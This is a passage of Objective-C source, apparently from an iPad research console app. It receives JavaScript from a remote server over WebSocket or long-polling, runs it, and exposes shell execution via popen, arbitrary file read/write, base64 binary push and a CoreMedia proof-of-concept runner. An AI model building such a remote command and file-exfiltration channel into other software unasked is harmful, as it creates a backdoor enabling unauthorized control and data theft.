        // 不再在此拉——welcome 走 LP 时 App 可能已冻住，dispatch_async(main) 排不进冻结队列。
        NSLog(@"[remote] server welcome received -> connected (LiveActivity already on)");
    } else if ([mt isEqualToString:@"push_js"]) {
        NSString *pid = [NSString stringWithFormat:@"%@", m[@"id"] ?: @""];
        NSString *code = [NSString stringWithFormat:@"%@", m[@"code"] ?: @""];
        g_rmtLastCode = [code copy];   // build61：记录 PC 推来的代码，供远程页「收到的代码」区显示
        rmtLogAdd([NSString stringWithFormat:@"[探针] 收到 push_js id=%@ · %lu 字符", pid, (unsigned long)code.length]);   // build66：本地面板也可见
        // build62：实时活动「收到段数」+ 最近代码预览（截断，避免超长代码撑爆灵动岛）
        g_rmtCodeCount++;
        NSString *lc = g_rmtLastCode;
        if (lc.length > 80) lc = [lc substringToIndex:80];
        // build63：Activity.update 也必须在主线程；切主线程（rmtHandleMessage 在消息线程）
        NSString *lc2 = [lc copy];
        int32_t cc = (int32_t)g_rmtCodeCount;
        dispatch_async(dispatch_get_main_queue(), ^{
            ryRemoteLiveActivityUpdate(cc, lc2.UTF8String);
        });
        dispatch_async(g_rmtQueue, ^{
            rmtExecuteJS(pid, code);
        });
    }
}

// 在 g_rmtQueue 上执行（调用方负责 dispatch），结果经 rmtDeliver 双模式回传
static void rmtExecuteJS(NSString *pid, NSString *code) {
    if (!g_rmtCtx) return;
    g_rmtCurId = pid;
    // ★ 与 Autorun/LAN 执行路径一致（main.m:3452）：优先走 engine.js 的 RYC_RUN。
    //   RYC_RUN 先 geval（全局作用域，保留 var 跨 push_js 共享）失败再 new Function(code)() 包裹重试，
    //   于是顶层 return 在远程模式同样合法。回落到直接 evaluateScript 以兼容无 engine 的环境。
    JSValue *runFn = g_rmtCtx[@"RYC_RUN"];
    JSValue *res = nil;
    @try {
        if (runFn && ![runFn isUndefined]) res = [runFn callWithArguments:@[code ? code : @""]];
        else res = [g_rmtCtx evaluateScript:(code ? code : @"")];
    } @catch (NSException *e) {
        res = nil;
    }
    NSString *out;
    BOOL ok = (g_rmtCtx.exception == nil);
    if (!ok) {
        out = [NSString stringWithFormat:@"[JS Error] %@", [g_rmtCtx.exception description]];
        g_rmtCtx.exception = nil;   // 已随 result 回传，清掉防累积
    } else {
        out = (res && ![res isUndefined]) ? [res description] : @"(undefined)";
    }
    if (out.length > 65536) out = [[out substringToIndex:65536] stringByAppendingString:@"\n...[truncated 64KB]"];
    rmtDeliver(@{@"type": @"result", @"id": pid, @"ok": @(ok), @"output": out});
    rmtLogAdd([NSString stringWithFormat:@"[回传] result id=%@ ok=%@ → %@",
               pid, ok ? @"true" : @"false", rmtLogTrunc(out, 600)]);   // build66：结果回传本地面板可见
    g_rmtCurId = nil;
}

static void rmtReceive(void) {
    NSURLSessionWebSocketTask *t = g_rmtTask;
    if (!t) return;
    [t receiveMessageWithCompletionHandler:^(NSURLSessionWebSocketMessage *msg, NSError *err) {
        if (t != g_rmtTask) return;                   // 已是新会话/重试，丢弃旧回调（防 beta 串台）
        if (err || !msg) {
            // 未收到 welcome 就出错 = 握手实际未完成（iPadOS beta didOpen 误触）→ 触发重试
            if ([g_rmtState isEqualToString:@"connected"])
                rmtTeardown(err.localizedDescription ?: @"closed");
            else
                rmtFailWhileConnecting(err.localizedDescription ?: @"closed", g_rmtGen);
            return;
        }
        NSString *text = (msg.type == NSURLSessionWebSocketMessageTypeString) ? msg.string
                         : [[NSString alloc] initWithData:msg.data encoding:NSUTF8StringEncoding];
        if (text.length) {
            NSData *jd = [text dataUsingEncoding:NSUTF8StringEncoding];
            NSDictionary *m = [NSJSONSerialization JSONObjectWithData:jd options:0 error:NULL];
            rmtHandleMessage(m);
        }
        rmtReceive();                                  // 重新挂接收循环
    }];
}

// build58：WSS 握手完成前不能挂 receive/send（iOS 会直接报 NSPOSIXErrorDomain 57
// "Socket is not connected"，请求根本不出网）。必须等 didOpenWithProtocol 再收发。
@interface RYRemoteWSDelegate : NSObject <NSURLSessionWebSocketDelegate>
@end
@implementation RYRemoteWSDelegate
- (void)URLSession:(NSURLSession *)session webSocketTask:(NSURLSessionWebSocketTask *)task
didOpenWithProtocol:(NSString *)protocol {
    if (task != g_rmtTask) return;
    NSLog(@"[remote] didOpen (handshake may be premature on iOS27b); sending auth, wait for welcome");
    rmtSend(@{@"type": @"auth", @"token": g_rmtToken ?: @""});
    rmtReceive();
}
- (void)URLSession:(NSURLSession *)session webSocketTask:(NSURLSessionWebSocketTask *)task
didCloseWithCode:(NSURLSessionWebSocketCloseCode)code reason:(NSData *)reason {
    if (task != g_rmtTask) return;
    NSString *rs = reason.length ? [[NSString alloc] initWithData:reason encoding:NSUTF8StringEncoding] : nil;
    NSString *msg = rs.length ? [NSString stringWithFormat:@"服务端关闭(%@)", rs] : @"服务端关闭";
    if ([g_rmtState isEqualToString:@"connected"])
        rmtTeardown(msg);
    else {
        g_rmtLastError = msg;   // 未收到 welcome 就被关：记原因并走重试/降级（build60 修复）
        rmtFailWhileConnecting(msg, g_rmtGen);
    }
}
- (void)URLSession:(NSURLSession *)session task:(NSURLSessionTask *)task
didCompleteWithError:(NSError *)error {
    if (task != g_rmtTask || !error) return;   // 正常关闭/主动取消时 g_rmtTask 已置 nil
    if ([g_rmtState isEqualToString:@"connected"])
        rmtTeardown(error.localizedDescription ?: @"连接已断开");
    else
        rmtFailWhileConnecting(error.localizedDescription ?: @"连接失败", g_rmtGen);
}
@end
static RYRemoteWSDelegate *g_rmtWSDelegate = nil;

static void rmtScheduleRetry(NSInteger gen) {
    if (gen != g_rmtGen) return;
    if (g_rmtAttempt >= g_rmtAttemptMax) {
        rmtTeardown(@"连接失败：已重试多次仍未完成握手（检查地址/网络/system 版本）");
        return;
    }
    g_rmtLastError = [NSString stringWithFormat:@"握手失败，1.5 秒后重试（第 %ld/%ld 次）",
                      (long)g_rmtAttempt, (long)g_rmtAttemptMax];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)1500 * NSEC_PER_MSEC),
                   dispatch_get_main_queue(), ^{
        if (gen == g_rmtGen && [g_rmtState isEqualToString:@"connecting"])
            rmtConnectOnce(gen);
    });
}

static void rmtFailWhileConnecting(NSString *reason, NSInteger gen) {
    if (gen != g_rmtGen) return;
    if (g_rmtAttempt >= g_rmtAttemptMax) {
        // WS 重试耗尽 → 自动降级长轮询（纯普通 HTTPS 请求，抗"只拦 WS"的网络，build60）
        g_rmtLastError = [NSString stringWithFormat:@"%@；WS 不通，自动切换长轮询模式...", reason];
        NSLog(@"[remote] WS retries exhausted -> switching to long-polling");
        rmtLPStart(gen);
        return;
    }
    rmtScheduleRetry(gen);
}

// build59：单次连接尝试。每次重建 JSContext；连上与否以「收到服务端 welcome」为准（见 rmtReceive）。
static void rmtConnectOnce(NSInteger gen) {
    if (gen != g_rmtGen) return;
    if (g_rmtTask) { [g_rmtTask cancel]; g_rmtTask = nil; }
    g_rmtAttempt++;
    rmtMakeContext();   // 专用 JSContext：print/console 流式回传；全套原语 + 桥库 + engine

    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
    // ★ V2.4.34：不要再给 WebSocket 会话设 timeoutIntervalForRequest。
    //   那是"单次请求数据超时"，对长连接而言会在空闲 20s 后把 socket 回收，
    //   等于逼着每次都触发 didCompleteWithError → 重试耗尽 → 降级长轮询。
    //   握手超时由 rmtConnectOnce 里的 12s dispatch_after 兜底，此处不设这个值。
    if (!g_rmtWSDelegate) g_rmtWSDelegate = [[RYRemoteWSDelegate alloc] init];
    g_rmtSession = [NSURLSession sessionWithConfiguration:cfg delegate:g_rmtWSDelegate delegateQueue:nil];
    NSURL *url = [NSURL URLWithString:g_rmtURL];
    if (!url) { g_rmtCtx = nil; return; }
    g_rmtTask = [g_rmtSession webSocketTaskWithURL:url];
    g_rmtState = @"connecting";
    g_rmtLastError = [NSString stringWithFormat:@"连接中（第 %ld/%ld 次尝试）",
                      (long)g_rmtAttempt, (long)g_rmtAttemptMax];
    [g_rmtTask resume];
    // 每次尝试单独挂握手超时兜底（仅在仍 connecting 时生效；welcome 到达即转为 connected）
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)12 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        if (gen == g_rmtGen && [g_rmtState isEqualToString:@"connecting"])
            rmtFailWhileConnecting(@"连接超时：12 秒内未收到服务端 welcome", gen);
    });
}

static void rmtMakeContext(void) {
    g_rmtCtx = [[JSContext alloc] init];
    g_rmtCtx.name = @"ryc-remote";
    g_rmtCtx.exceptionHandler = ^(JSContext *c, JSValue *e) {
        NSString *out = [NSString stringWithFormat:@"[JS Error] %@", [e description]];
        if (g_rmtCurId) rmtDeliver(@{@"type": @"result", @"id": g_rmtCurId, @"ok": @NO, @"output": out});
        c.exception = nil;
    };
    g_rmtCtx[@"print"] = ^(id arg) {
        NSMutableArray *parts = [NSMutableArray array];
        if ([arg isKindOfClass:[NSArray class]]) { for (id a in arg) [parts addObject:[a description]]; }
        else if (arg != nil && ![arg isEqual:[NSNull null]]) { [parts addObject:[arg description]]; }
        NSString *txt = [parts componentsJoinedByString:@" "];
        rmtLogAdd([NSString stringWithFormat:@"[输出] %@", rmtLogTrunc(txt, 2000)]);   // build66：print 输出本地面板可见
        rmtDeliver(@{@"type": @"log", @"text": txt});
    };
    [g_rmtCtx evaluateScript:@"var console={log:function(){print.apply(null,arguments);},error:function(){print.apply(null,arguments);},info:function(){print.apply(null,arguments);},warn:function(){print.apply(null,arguments);}};"];
    installPrimitives(g_rmtCtx);
    loadBridgeFiles(g_rmtCtx);
    NSString *eng = loadEngineSource();
    if (eng && [eng length]) [g_rmtCtx evaluateScript:eng];
}

// ---- 长轮询（long-polling）降级通道（build60）----
// 适用场景：学校 4G 等网络 TLS 握手能过但掐 WS 数据帧。全部走普通 HTTPS 请求：
//   register 一次拿 did/lpToken → 循环 GET poll（服务端挂起至有消息/25s 超时）→ POST send 回传。
// 任意时刻都有一个 in-flight 请求，NAT 映射天然保温，无需额外心跳。
static void rmtLPSend(NSDictionary *dict) {
    if (!g_rmtLPBase || !g_rmtDID || !g_rmtLPSession) return;
    NSMutableDictionary *m = [dict mutableCopy];
    m[@"did"] = g_rmtDID;
    m[@"lptoken"] = g_rmtLPToken;
    NSData *body = [NSJSONSerialization dataWithJSONObject:m options:0 error:NULL];
    if (!body) return;
    NSMutableURLRequest *rq = [NSMutableURLRequest requestWithURL:
        [NSURL URLWithString:[g_rmtLPBase stringByAppendingString:@"/lp/device/send"]]];
    rq.HTTPMethod = @"POST";
    [rq setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    rq.HTTPBody = body;
    NSURLSessionDataTask *tk = [g_rmtLPSession dataTaskWithRequest:rq completionHandler:nil];
    [tk resume];
}

static void rmtLPStart(NSInteger gen) {
    if (gen != g_rmtGen) return;
    if (g_rmtTask) { [g_rmtTask cancel]; g_rmtTask = nil; }
    if (g_rmtLPSession) { [g_rmtLPSession invalidateAndCancel]; g_rmtLPSession = nil; }
    if (!g_rmtQueue) g_rmtQueue = dispatch_queue_create("ryc.remote.js", DISPATCH_QUEUE_SERIAL);
    if (!g_rmtCtx) rmtMakeContext();
    rmtSetMode(@"lp");          // V2.4.34：降级长轮询后把灵动岛标签从 WS 纠成 LP（rmtSetMode 单点写 g_rmtMode 并推 LA）
    g_rmtState = @"connecting";
    g_rmtLPFails = 0;
    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
    cfg.timeoutIntervalForRequest = 40;   // poll 最长挂 25s，40s 预算足够
    g_rmtLPSession = [NSURLSession sessionWithConfiguration:cfg];

    NSData *body = [NSJSONSerialization dataWithJSONObject:
        @{@"token": g_rmtToken ?: @"", @"name": @"ipad-ryconsole"} options:0 error:NULL];
    NSMutableURLRequest *rq = [NSMutableURLRequest requestWithURL:
        [NSURL URLWithString:[g_rmtLPBase stringByAppendingString:@"/lp/device/register"]]];
    rq.HTTPMethod = @"POST";
    [rq setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    rq.HTTPBody = body;
    [[g_rmtLPSession dataTaskWithRequest:rq completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
        if (gen != g_rmtGen) return;
        if (err || !data) {
            rmtTeardown([NSString stringWithFormat:@"长轮询注册失败：%@",
                         err.localizedDescription ?: @"无响应（检查地址）"]);
            return;
        }
        NSDictionary *m = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
        if (![m isKindOfClass:[NSDictionary class]] || ![m[@"ok"] boolValue]) {
            NSString *why = [m isKindOfClass:[NSDictionary class]]
                            ? [NSString stringWithFormat:@"%@", m[@"error"]] : @"响应异常";
            rmtTeardown([NSString stringWithFormat:@"长轮询注册被拒：%@", why]);
            return;
        }
        g_rmtDID = [NSString stringWithFormat:@"%@", m[@"did"] ?: @""];
        g_rmtLPToken = [NSString stringWithFormat:@"%@", m[@"lpToken"] ?: @""];
        g_rmtState = @"connected";
        g_rmtLastError = @"";
        NSLog(@"[remote] LP registered did=%@ -> connected", g_rmtDID);
        rmtLPPoll(gen);
    }] resume];
}

static void rmtLPPoll(NSInteger gen) {
    if (gen != g_rmtGen || ![g_rmtMode isEqualToString:@"lp"] || !g_rmtLPSession) return;
    NSString *u = [NSString stringWithFormat:@"%@/lp/device/poll?did=%@&lptoken=%@&wait=25",
                   g_rmtLPBase, g_rmtDID, g_rmtLPToken];
    [[g_rmtLPSession dataTaskWithURL:[NSURL URLWithString:u]
        completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
        if (gen != g_rmtGen || ![g_rmtMode isEqualToString:@"lp"]) return;
        if (err || !data) {
            g_rmtLPFails++;
            if (g_rmtLPFails > 5) {
                rmtTeardown(@"长轮询连续失败（网络中断？）");
                return;
            }
            g_rmtLastError = [NSString stringWithFormat:@"长轮询抖动，1 秒后重试（%ld/5）", (long)g_rmtLPFails];
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)1 * NSEC_PER_SEC),
                           dispatch_get_main_queue(), ^{
                if (gen == g_rmtGen) rmtLPPoll(gen);
            });
            return;
        }
        NSDictionary *m = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
        if (![m isKindOfClass:[NSDictionary class]] || ![m[@"ok"] boolValue]) {
            rmtTeardown(@"长轮询会话已失效（服务端重启？重新点连接即可）");
            return;
        }
        g_rmtLPFails = 0;
        NSArray *msgs = m[@"msgs"];
        for (NSDictionary *one in msgs) rmtHandleMessage(one);
        rmtLPPoll(gen);   // 立即续挂下一轮
    }] resume];
}

static NSString *rmtStart(NSString *baseURL, NSString *token) {
    if (g_rmtTask || g_rmtLPSession) rmtStop();
    NSString *urlStr = rmtNormalizeURL(baseURL);
    NSString *baseStr = rmtNormalizeBase(baseURL);
    if (!urlStr || !baseStr) return @"{\"ok\":false,\"error\":\"地址无法解析\"}";
    if (!g_rmtQueue) g_rmtQueue = dispatch_queue_create("ryc.remote.js", DISPATCH_QUEUE_SERIAL);
    g_rmtGen++;                          // 作废旧会话的悬空回调/重试
    g_rmtURL = [urlStr copy];
    g_rmtLPBase = [baseStr copy];        // 长轮询降级备用（build60）
    g_rmtToken = [token copy];
    rmtSetMode(@"ws");          // V2.4.34：拉起灵动岛时即写对初始标签（g_rmtMode 已在 teardown 复位为 ws，这里确保 LA 一致）
    g_rmtAttempt = 0;
    // build64：★ 镜像监听 start: —— 保活 + 实时活动必须在「用户点连接」的入口就拉起，
    // 绝不能等 welcome 网络回调：LP 长轮询要挂 25s，那时 App 可能已划后台冻住 →
    // dispatch_async(main) 排不进冻结的主队列 → begin/LA 永远不执行 → 既没保活(60s 断)也没灵动岛。
    // 这里在前台入口拉起，音频立刻播放 → App 不会被 suspended → 划后台也不断连。
    [[RYKeepAlive shared] begin:@"remote-keepalive"];
    g_rmtCodeCount = 0;
    {
        NSString *rmtSrv = [rmtServerHost() copy];
        NSString *rmtMd  = [g_rmtMode copy];
        dispatch_async(dispatch_get_main_queue(), ^{
            ryRemoteLiveActivityStart(rmtSrv.UTF8String, rmtMd.UTF8String);
        });
    }
    rmtStartLATimer();
    rmtConnectOnce(g_rmtGen);
    NSDictionary *st = @{@"ok": @YES, @"url": urlStr, @"state": g_rmtState};
    NSData *jd = [NSJSONSerialization dataWithJSONObject:st options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"{\"ok\":true}";
}

static NSString *rmtStatus(void) {
    NSUInteger n = g_rmtCtx ? 1 : 0;
    NSDictionary *d = @{@"state": g_rmtState, @"ctx": @(n != 0), @"mode": g_rmtMode ?: @"ws",
                        @"lastError": g_rmtLastError ?: @""};
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding]
              : [NSString stringWithFormat:@"{\"state\":\"%@\",\"ctx\":%@,\"lastError\":\"\"}", g_rmtState, n ? @"true" : @"false"];
}

// V2.4.24：跨文件导出 —— MainShell 的 RYRemotePane（Autorun 页内「远程」分页）调用
NSString *RYRemoteStart(NSString *url, NSString *token) { return rmtStart(url, token); }
NSString *RYRemoteStop(void)  { return rmtStop(); }
NSString *RYRemoteStatus(void){ return rmtStatus(); }
// build66：跨文件导出 —— 远程页 1s 轮询时把新增的 [探针]/[输出]/[回传] 事件取走显示（取走即清空）
NSString *RYRemoteDrainLogs(void) {
    if (!g_rmtLogLines) return @"";
    NSMutableString *out = [NSMutableString string];
    @synchronized (g_rmtLogLines) {
        for (NSString *l in g_rmtLogLines) [out appendFormat:@"%@\n", l];
        [g_rmtLogLines removeAllObjects];
    }
    return out;
}
NSString *RYRemoteLastCode(void) { return g_rmtLastCode ?: @""; }   // build61：远程页「收到的代码」
BOOL RYRemoteIsActive(void) { return ![g_rmtState isEqualToString:@"idle"]; }  // build61：互斥查询

static void installPrimitives(JSContext *ctx) {
    // V2.6.0：元原语（compiled in，全能力域）—— 注册进 ctx 后自动进 __ry_gate 放行系统
    RYInstallMetaPrimitives(ctx);
    RYInstallMetaRuntime(ctx);
    RYInstallBridgeExtras(ctx);   // V2.6.4：#27 回调 trampoline + #26 PAC 对象句柄
    // V2.6.9：内嵌 App CLI（数据命令只回数据，不开 GUI）
    ctx[@"appList"] = ^NSDictionary *(NSDictionary *opts) {
        BOOL only = [opts[@"applicable"] boolValue];
        NSArray *list = only ? [[RYMetricApp shared] applicableApps] : [[RYMetricApp shared] allApps];
        NSMutableArray *arr = [NSMutableArray array];
        for (RYAppInfo *i in list) {
            BOOL opened = [[RYMetricApp shared] isAppOpened:i.key];
            BOOL bg = [[[RYMetricApp shared] backgroundedKeys] containsObject:i.key];
            [arr addObject:@{@"key":i.key, @"name":i.name, @"detail":i.detail ?: @"",
                             @"minOS":i.minOS ?: @"", @"maxOS":i.maxOS ?: @"",
                             @"opened":@(opened), @"background":@(bg)}];
        }
        return @{@"ok":@YES, @"count":@(arr.count), @"apps":arr};
    };
    ctx[@"mmProcesses"] = ^NSDictionary *(NSDictionary *opts) {
        NSString *raw = [[RYMetricApp shared] dataForApp:@"metric"];
        NSData *d = [raw dataUsingEncoding:NSUTF8StringEncoding];
        NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
        if (![j isKindOfClass:[NSDictionary class]] || ![j[@"ok"] boolValue])
            return @{@"ok":@NO, @"error":(j[@"error"] ?: raw ?: @"trace-failed")};
        NSArray *procs = j[@"processes"] ?: @[];
        NSString *q = opts[@"search"];
        if ([q isKindOfClass:[NSString class]] && q.length) {
            NSMutableArray *f = [NSMutableArray array];
            for (NSDictionary *p0 in procs) {
                NSString *n = p0[@"name"] ?: @"";
                NSString *path = p0[@"path"] ?: @"";
                if ([n rangeOfString:q options:NSCaseInsensitiveSearch].location != NSNotFound ||
                    [path rangeOfString:q options:NSCaseInsensitiveSearch].location != NSNotFound) [f addObject:p0];
            }
            procs = f;
        }
        NSString *sort = opts[@"sort"];
        if ([sort isKindOfClass:[NSString class]] && sort.length) {
            NSString *key = [sort hasPrefix:@"-"] ? [sort substringFromIndex:1] : sort;
            BOOL asc = ![sort hasPrefix:@"-"];
            if (![key isEqualToString:@"pid"] && ![key isEqualToString:@"mem"] && ![key isEqualToString:@"cpu"] && ![key isEqualToString:@"threads"])
                key = @"pid";
            procs = [procs sortedArrayUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
                id av = a[key] ?: @0, bv = b[key] ?: @0;
                NSComparisonResult r = [av compare:bv];
                return asc ? r : -r;
            }];
        }
        NSInteger lim = [opts[@"limit"] integerValue];
        if (lim > 0 && lim < (NSInteger)procs.count) procs = [procs subarrayWithRange:NSMakeRange(0, (NSUInteger)lim)];
        return @{@"ok":@YES, @"count":@(procs.count), @"total":j[@"count"] ?: @(procs.count), @"processes":procs};
    };
    // CoreMedia PoC：CLI 只回数据；产物自动落盘 Documents，export=YES 时把 bin 读成 base64 一起回
    ctx[@"coreMediaPoC"] = ^NSDictionary *(NSDictionary *opts) {
        NSString *raw = [[RYMetricApp shared] dataForApp:@"coremedia"];
        NSData *d = [raw dataUsingEncoding:NSUTF8StringEncoding];
        NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
        NSMutableDictionary *out = [NSMutableDictionary dictionaryWithDictionary:j ?: @{@"ok":@NO,@"error":raw ?: @"no-data"}];
        BOOL exp = [opts[@"export"] boolValue];
        if (exp) {
            NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
            NSString *base = docs.firstObject;
            NSMutableArray *files = [NSMutableArray array];
            NSArray *all = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:base error:nil] ?: @[];
            for (NSString *f in all) {
                NSString *ext = [f pathExtension].lowercaseString;
                // 真源码产物：<目标文件名>.bin 或 <目录名>.zip（不是 txt 日志）
                if ([ext isEqualToString:@"bin"] || [ext isEqualToString:@"zip"]) {
                    NSString *fp = [base stringByAppendingPathComponent:f];
                    NSData *fd = [NSData dataWithContentsOfFile:fp];
                    [files addObject:@{@"name":f, @"size":@(fd.length), @"ext":ext,
                                       @"b64":(fd ? [fd base64EncodedStringWithOptions:0] : @"")}];
                }
            }
            out[@"artifacts"] = files;
        }
        return out;
    };
    // CLI：指定绝对路径跑 CoreMedia PoC（同步阻塞，不开 GUI；与 GUI Run 共用链，无互斥锁）
    ctx[@"coreMediaPoCRun"] = ^NSDictionary *(NSString *path) {
        NSString *raw = [[RYMetricApp shared] runCoreMediaPoCAtPath:path];
        NSData *d = [raw dataUsingEncoding:NSUTF8StringEncoding];
        NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
        return j ?: @{@"ok":@NO, @"error":(raw ?: @"run-failed")};
    };
    ctx[@"appOpen"] = ^NSDictionary *(NSString *key) {
        UIViewController *base = nil;
        for (UIScene *sc in UIApplication.sharedApplication.connectedScenes) {
            if (![sc isKindOfClass:[UIWindowScene class]]) continue;
            for (UIWindow *ww in ((UIWindowScene *)sc).windows) if (ww.isKeyWindow) { base = ww.rootViewController; break; }
            if (base) break;
        }
        while (base.presentedViewController) base = base.presentedViewController;
        NSString *err = [[RYMetricApp shared] openApp:key from:base];
        return err ? @{@"ok":@NO, @"error":err} : @{@"ok":@YES, @"key":key};
    };
    ctx[@"appMinimize"] = ^NSDictionary *(NSString *key) { [[RYMetricApp shared] minimizeApp:key]; return @{@"ok":@YES}; };
    ctx[@"appClose"] = ^NSDictionary *(NSString *key) { [[RYMetricApp shared] closeApp:key]; return @{@"ok":@YES}; };
    ctx[@"appStatus"] = ^NSDictionary *(void) {
        return @{@"ok":@YES, @"background":[[RYMetricApp shared] backgroundedKeys]};
    };
    // 兼容旧名（直接调宿主方法，不经 JSValue）
    ctx[@"mmOpen"] = ^NSDictionary *(void) {
        UIViewController *base = nil;
        for (UIScene *sc in UIApplication.sharedApplication.connectedScenes) {
            if (![sc isKindOfClass:[UIWindowScene class]]) continue;
            for (UIWindow *ww in ((UIWindowScene *)sc).windows) if (ww.isKeyWindow) { base = ww.rootViewController; break; }
            if (base) break;
        }
        while (base.presentedViewController) base = base.presentedViewController;
        NSString *e = [[RYMetricApp shared] openApp:@"metric" from:base];
        return e ? @{@"ok":@NO, @"error":e} : @{@"ok":@YES};
    };
    ctx[@"mmMinimize"] = ^NSDictionary *(void) { [[RYMetricApp shared] minimizeApp:@"metric"]; return @{@"ok":@YES}; };
    ctx[@"mmClose"] = ^NSDictionary *(void) { [[RYMetricApp shared] closeApp:@"metric"]; return @{@"ok":@YES}; };
    ctx[@"mmStatus"] = ^NSDictionary *(void) {
        return @{@"ok":@YES, @"background":[[RYMetricApp shared] backgroundedKeys]};
    };
ctx[@"runCommand"]=^NSString*(NSString *cmd){
                FILE *fp=popen([cmd UTF8String],"r");
                if(!fp) return @"[runCommand: popen failed]";
                NSMutableData *d=[NSMutableData data]; char buf[4096];
                while(fgets(buf,sizeof(buf),fp)) [d appendBytes:buf length:strlen(buf)];
                pclose(fp);
                NSString *s=[[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
                return s?:@"";
            };

            // 文件 IO（沙盒内，相对路径基于 Documents）
            NSString *(^docPath)(NSString*)=^(NSString *p){
                NSArray *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES);
                NSString *base=docs.firstObject;
                if([p hasPrefix:@"/"]) return p;
                return [base stringByAppendingPathComponent:p];
            };
            ctx[@"readFile"]=^NSString*(NSString *path){
                NSError *e; NSString *c=[NSString stringWithContentsOfFile:docPath(path) encoding:NSUTF8StringEncoding error:&e];
                return c?:[NSString stringWithFormat:@"[readFile error] %@",e.localizedDescription];
            };
            ctx[@"writeFile"]=^NSString*(NSString *path, NSString *content){
                NSError *e; BOOL ok=[content writeToFile:docPath(path) atomically:YES encoding:NSUTF8StringEncoding error:&e];
                return ok?@"ok":[NSString stringWithFormat:@"[writeFile error] %@",e.localizedDescription];
            };
            // V2.5.3：base64 → 二进制文件（dylib/IPA 等二进制热推到设备，绕过 writeFile 仅文本的坑）
            ctx[@"fileWriteB64"]=^NSDictionary*(NSString *path, NSString *b64){
                if (![path isKindOfClass:[NSString class]] || path.length==0)
                    return @{@"ok":@NO, @"error":@"path required"};
                if (![b64 isKindOfClass:[NSString class]] || b64.length==0)
                    return @{@"ok":@NO, @"error":@"b64 required"};
                NSData *data=[[NSData alloc] initWithBase64EncodedString:b64 options:NSDataBase64DecodingIgnoreUnknownCharacters];
                if (!data || data.length==0) return @{@"ok":@NO, @"error":@"base64 decode failed"};
                NSString *full=docPath(path);
                [[NSFileManager defaultManager] createDirectoryAtPath:[full stringByDeletingLastPathComponent]
                                          withIntermediateDirectories:YES attributes:nil error:nil];
                NSError *e=nil; BOOL ok=[data writeToFile:full options:NSDataWritingAtomic error:&e];
                return ok ? @{@"ok":@YES, @"path":path, @"bytes":@(data.length)}
                          : @{@"ok":@NO, @"error":(e.localizedDescription ?: @"write failed")};
            };
            // V2.7.3：结构化文件回传通道 —— 读/写/回传统一走二进制 + base64，避免 readFile 的 UTF8 字符串
            //   大文件一次性塞进 eval 返回会崩，故 fileReadB64 支持 offset/length 分块（默认上限 512KB）。
            ctx[@"fileReadB64"]=^NSDictionary*(NSString *path, NSDictionary *opts){
                if (![path isKindOfClass:[NSString class]] || path.length==0)
                    return @{@"ok":@NO, @"error":@"path required"};
                NSString *full=docPath(path);
                NSFileManager *fm=[NSFileManager defaultManager];
                NSDictionary *attr=[fm attributesOfItemAtPath:full error:NULL];
                if (!attr) return @{@"ok":@NO, @"error":@"not found", @"path":full};
                BOOL isDir=[attr[NSFileType] isEqualToString:NSFileTypeDirectory];
                if (isDir) return @{@"ok":@NO, @"error":@"is directory", @"path":full};
                NSInteger size=[attr[NSFileSize] integerValue];
                NSInteger offset=0, length=size;
                if ([opts isKindOfClass:[NSDictionary class]]) {
                    id o=opts[@"offset"], l=opts[@"length"];
                    if ([o isKindOfClass:[NSNumber class]]) offset=[o integerValue];
                    if ([l isKindOfClass:[NSNumber class]]) length=[l integerValue];
                }
                if (offset<0) offset=0;
                if (offset>size) offset=size;
                if (length<0) length=0;
                if (length>512*1024) length=512*1024;   // ★ 单次上限：防止大 base64 撑爆 JSContext
                NSInteger avail=size-offset;
                if (length>avail) length=avail;
                NSData *chunk=nil;
                if (length>0) {
                    NSFileHandle *fh=[NSFileHandle fileHandleForReadingAtPath:full];
                    if (!fh) return @{@"ok":@NO, @"error":@"cannot open"};
                    @try {
                        [fh seekToFileOffset:offset];
                        chunk=[fh readDataOfLength:length];
                        [fh closeFile];
                    } @catch (NSException *e) {
                        return @{@"ok":@NO, @"error":(e.reason?:@"read failed")};
                    }
                } else chunk=[NSData data];
                NSInteger end=offset+chunk.length;
                return @{@"ok":@YES, @"name":[full lastPathComponent], @"size":@(size),
                         @"bytes":@(chunk.length), @"offset":@(offset), @"end":@(end),
                         @"hasMore":@(end<size), @"path":full,
                         @"b64":[chunk base64EncodedStringWithOptions:0]};
            };
            // V2.8.1：二进制追加（配合 fileWriteB64 首块 + 后续块，实现大文件分块上传）
            ctx[@"fileAppendB64"]=^NSDictionary*(NSString *path, NSString *b64){
                if (![path isKindOfClass:[NSString class]] || path.length==0)
                    return @{@"ok":@NO, @"error":@"path required"};
                if (![b64 isKindOfClass:[NSString class]]) return @{@"ok":@NO, @"error":@"b64 required"};
                NSData *data=[[NSData alloc] initWithBase64EncodedString:b64 options:NSDataBase64DecodingIgnoreUnknownCharacters];
                if (!data) return @{@"ok":@NO, @"error":@"base64 decode failed"};
                NSString *full=docPath(path);
                NSFileManager *fm=[NSFileManager defaultManager];
